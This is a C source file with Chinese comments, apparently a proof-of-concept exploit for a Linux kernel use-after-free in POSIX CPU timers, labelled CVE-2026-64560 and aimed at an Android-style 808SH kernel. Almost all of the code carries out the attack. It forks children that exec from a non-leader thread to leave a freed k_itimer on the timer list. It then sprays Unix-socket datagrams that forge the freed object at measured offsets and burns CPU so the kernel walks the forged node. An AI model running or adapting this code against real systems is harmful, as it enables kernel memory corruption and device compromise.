/* cve_2026_64560_forge.c —— 伪造型：把 freed k_itimer 覆盖成"已到期的一次性 CPU 定时器"
 *
 * 布局（808SH kernel.elf 实测，docs §3.0.2）：
 *   it.cpu.entry.next @0x78, entry.prev @0x80, expires @0x88, incr @0x90,
 *   task @0x98, firing @0xa0；对象 0xF0。
 *
 * 思路：
 *   1) child：arm 一次性 CLOCK_PROCESS_CPUTIME_ID → 非 leader exec（确定性 UAF，节点留在 sig->cpu_timers）；
 *   2) helper：用 AF_UNIX dgram 喷 skb，正文里按 HEADROOM 平移铺伪 k_itimer：
 *        next/prev = 0x4141…（未映射 ⇒ __list_del_entry_valid 解引用即 fault = 命中信号）
 *        expires=0、incr=0、task=0、firing=0
 *   3) 再 arm 一个 CPU 定时器并烧 CPU，逼 run_posix_cpu_timers() 走到该节点。
 *
 * 用法：HEADROOM=64 MSG_N=512 ./cve_2026_64560_forge
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/wait.h>

static char g_self[256];
static int env_on(const char *k, int d) { const char *v = getenv(k); return v ? atoi(v) : d; }
static void put(unsigned char *b, int len, int off, unsigned long v) {
    if (off < 0 || off + 8 > len) return;
    memcpy(b + off, &v, 8);
}
static void burn_cpu_ms(int ms) {
    struct timespec t0, t;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &t);
        long el = (t.tv_sec - t0.tv_sec) * 1000 + (t.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms) break;
        __asm__ volatile("yield" ::: "memory");
    }
}

static int spawn_skbs(int n, int hr) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0) { perror("socketpair"); return -1; }
    int big = 1 << 20;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
    setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));

    int len = 0xB0;                       /* 覆盖到 firing(0xa0) */
    unsigned char buf[0x100];
    memset(buf, 0, sizeof(buf));
    /* 对象内偏移 - headroom = 正文内偏移 */
    put(buf, len, 0x78 - hr, 0x4141414141414141UL);   /* entry.next  → 未映射 */
    put(buf, len, 0x80 - hr, 0x4141414141414142UL);   /* entry.prev  → 未映射 */
    put(buf, len, 0x88 - hr, 0);                      /* expires = 0 (已到期) */
    put(buf, len, 0x90 - hr, 0);                      /* incr = 0 (一次性) */
    put(buf, len, 0x98 - hr, 0);                      /* task = 0 */
    put(buf, len, 0xa0 - hr, 0);                      /* firing = 0 */

    int ok = 0;
    for (int i = 0; i < n; i++)
        if (send(sv[0], buf, (size_t)len, MSG_DONTWAIT) == len) ok++;
    fprintf(stderr, "[forge] skb ok=%d/%d len=%d headroom=%d\n", ok, n, len, hr);
    return ok;
}

static int helper_main(void) {
    int n = env_on("MSG_N", 512);
    int hr = env_on("HEADROOM", 64);
    spawn_skbs(n, hr);

    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) == 0) {
        struct itimerspec its;
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = 1000;
        timer_settime(t, 0, &its, NULL);
    }
    burn_cpu_ms(500);
    if (t) timer_delete(t);
    fprintf(stderr, "[forge] helper done\n");
    return 0;
}

static void *exec_thread(void *arg) {
    (void)arg;
    char *argv[] = { g_self, (char *)"--helper", NULL };
    execve(g_self, argv, environ);
    _exit(111);
}

static int child_attempt(void) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t t = 0;
    if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t) != 0) _exit(112);
    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000;           /* 一次性：incr 保持 0 */
    timer_settime(t, 0, &its, NULL);
    pthread_t th;
    if (pthread_create(&th, NULL, exec_thread, NULL) != 0) _exit(113);
    for (;;) pause();
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--helper") == 0) return helper_main();
    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s", "/data/local/tmp/cve_2026_64560_forge");
    else g_self[n] = 0;

    int rounds = env_on("ROUNDS", 20), children = env_on("CHILDREN", 4);
    fprintf(stderr, "[forge] rounds=%d children=%d msg_n=%d headroom=%d\n",
            rounds, children, env_on("MSG_N", 512), env_on("HEADROOM", 64));
    for (int r = 0; r < rounds; r++) {
        pid_t pids[64];
        if (children > 64) children = 64;
        for (int c = 0; c < children; c++) {
            pid_t p = fork();
            if (p == 0) child_attempt();
            pids[c] = p;
        }
        for (int c = 0; c < children; c++) if (pids[c] > 0) waitpid(pids[c], NULL, 0);
        if ((r % 5) == 0) fprintf(stderr, "[forge] round %d/%d alive\n", r, rounds);
    }
    fprintf(stderr, "[forge] done, no observable crash\n");
    return 0;
}
